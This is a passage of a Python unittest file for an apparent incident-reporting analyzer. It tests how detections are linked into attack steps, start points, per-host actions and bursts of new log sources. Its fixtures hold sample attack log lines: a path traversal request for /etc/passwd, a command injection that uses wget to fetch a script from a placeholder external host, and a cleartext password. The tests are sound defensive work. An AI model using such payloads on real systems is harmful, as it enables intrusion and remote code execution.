               "findings": [f(1, "web.cmd", "Command injection", [0, 1]), f(2, "leak.secret", "Credential in clear", [1, 2])]}
        model = incident.build(res, set())
        text = incident.link_sentence(model["steps"][1])
        self.assertIn("1 of these events also matched step 1 (Command injection)", text)
        self.assertNotIn("most likely led to", text)


class NoLinkTest(unittest.TestCase):
    def test_earliest_sign_when_nothing_links(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        src = Path(tmp) / "src"
        build_case(src)
        ed = Path(tmp) / "case"
        stream_copy(src, ed)
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        md = (out / "incident_report.md").read_text(encoding="utf-8")
        sit = md[md.find("Summary"):md.find("Timeline")].replace("**", "")
        self.assertIn("item 1 of What happened", sit)                    # Z: the scenario's first item
        self.assertNotIn("most likely led to", md)
        # generic: an investigation without commands or credentials says so in one line, no empty answers
        self.assertIn("Not seen: commands, credentials in clear, data taken out.", sit)
        self.assertNotIn("Commands:", sit)

    def test_a_detection_spread_over_the_period_is_not_how_it_started(self):
        # owner, shapes #1, 2026-12-10: "the initial entry makes no sense": Path traversal seen over the whole period
        # (thousands of events across weeks) was told as the entry point that later steps linked back to
        from voyager.analyzers import incident
        H = 3600

        def step(i, rule, title, t0, t1, hits):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": t0 * H, "t1": t1 * H,
                    "count": len(hits), "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"period": [0, 600 * H - 1],
               "hits": [{"t": 2 * H, "host": "web-01", "raw": "GET /../../etc/passwd HTTP/1.1"},
                        {"t": 590 * H, "host": "web-01", "raw": "GET /../../etc/passwd HTTP/1.1"},
                        {"t": 369 * H, "host": "web-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"},
                        {"t": 370 * H, "host": "web-01", "raw": f"GET /x.sh HTTP/1.1 from {EXT}"}],
               "findings": [step(0, "web.traversal", "Path traversal", 2, 590, [0, 1]),
                            step(1, "web.cmd", "Command injection", 369, 369, [2]),
                            step(2, "web.sqli", "SQL injection", 370, 370, [3])]}
        model = incident.build(res, set())
        start = dict(incident.summary(res, model))["How it started"]
        self.assertIn("Command injection", start)
        self.assertNotIn("Path traversal", start)
        crit = dict(incident.scope(res, model))["Criterion: How it started"]
        self.assertIn("at least half the period", crit)

    def test_each_action_names_its_steps_and_hosts(self):
        # field digest v21: "Rotate every credential and key that appeared in clear" left the reader to find which
        # steps and hosts each action is about
        from voyager.analyzers import incident

        def step(i, rule, title, host, t):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": t, "t1": t, "count": 1,
                    "sev": "high", "criterion": "", "detail": "", "hits": [i]}
        res = {"hits": [{"t": 100, "host": "web-01", "raw": "password=Winter2026x"},
                        {"t": 200, "host": "app-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"}],
               "findings": [step(0, "leak.secret", "Credential in clear", "web-01", 100),
                            step(1, "web.cmd", "Command injection", "app-01", 200)]}
        acts = incident.actions(incident.build(res, set()))
        self.assertIn(("Credential access (step 1 on web-01)",), [(k,) for k, _ in acts])
        self.assertIn(("Execution (step 2 on app-01)",), [(k,) for k, _ in acts])

    def test_changes_of_several_kinds_are_counted_by_kind(self):
        from voyager.analyzers import incident
        H = 3600

        def ctx(src, rule, title, h):
            return {"id": src + rule, "rule": rule, "title": title, "source": src, "t0": h * H, "t1": 599 * H,
                    "count": 7, "sev": "medium", "criterion": "", "detail": ""}
        res = {"period": [0, 600 * H - 1], "hits": [],
               "findings": [ctx("vault", "timeline.new", "New source", 245),
                            ctx("syslog", "timeline.back", "Back after a silence", 246),
                            ctx("audit", "timeline.busy", "Busy window", 400)]}
        line = dict(incident.summary(res, incident.build(res, set())))["Changes in the period"]
        self.assertIn("3 changes in 2 bursts (1 source appeared, 1 came back after a silence, 1 had a busy window)",
                      line)

    def test_changes_are_told_as_bursts_holding_the_steps(self):
        # owner, shapes #1, 2026-12-10: the activity centres on when new logs appeared and a window that stayed very
        # active; "16 sources started or spiked; they are not attack patterns" hid that steps 1-8 came from them
        from voyager.analyzers import incident
        H = 3600

        def new(src, h, active=1):
            return {"id": src, "rule": "timeline.new", "title": "New source", "source": src, "t0": h * H,
                    "t1": 600 * H - 1, "count": 7, "sev": "medium", "criterion": "", "detail": "", "active": active}

        def step(i, rule, title, src, h):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": src, "t0": h * H, "t1": None, "count": 1,
                    "sev": "high", "criterion": "", "detail": "", "hits": [i]}
        res = {"period": [0, 600 * H - 1],
               "hits": [{"t": 245 * H + 960, "host": "vault-01", "raw": "password=Winter2026x"},
                        {"t": 369 * H, "host": "web-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"}],
               "findings": [new("vault", 245), new("syslog", 263), new("nginx", 263), new("waf", 263),
                            new("audit", 360), new("logs", 369, active=161), new("late", 532, active=68),
                            step(0, "leak.secret", "Credential in clear", "vault", 245),
                            step(1, "web.cmd", "Command injection", "logs", 369)]}
        line = dict(incident.summary(res, incident.build(res, set())))["Changes in the period"]
        self.assertIn("7 sources appeared in 4 bursts", line)
        self.assertIn(f"{incident.when(245 * H)} (C1, where step 1 was seen)", line)
        self.assertIn(f"{incident.when(263 * H)} (C2, C3, C4)", line)
        self.assertIn(f"{incident.when(360 * H)} to {incident.when(369 * H)} (C5, C6, where step 2 was seen)", line)
        self.assertIn("busy from then on: C6 (events in 161 of the 231 hours after it appeared)", line)
        self.assertIn("C7 (events every hour since it appeared)", line)
        self.assertNotIn("not attack patterns", line)
        crit = dict(incident.scope(res, incident.build(res, set())))["Criterion: Changes in the period"]
        self.assertIn("less than 12 hours apart", crit)
        self.assertIn("at least half", crit)

    def test_context_only_action_does_not_point_at_steps(self):
        # generic: an investigation with spikes but no attack steps has no "steps above" to blame
        from voyager.analyzers.incident import actions
        acts = dict(actions({"steps": [], "phases": [], "context": [{"n": "C1"}]}))
        self.assertEqual(list(acts), ["New sources and spikes"])
        self.assertNotIn("steps above", acts["New sources and spikes"])

    def test_empty_store_still_writes_a_report(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "case"
        ed.mkdir()
        (ed / "case.json").write_text(json.dumps({"seeds": []}), encoding="utf-8")
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        self.assertIn("No detections", (out / "incident_report.md").read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
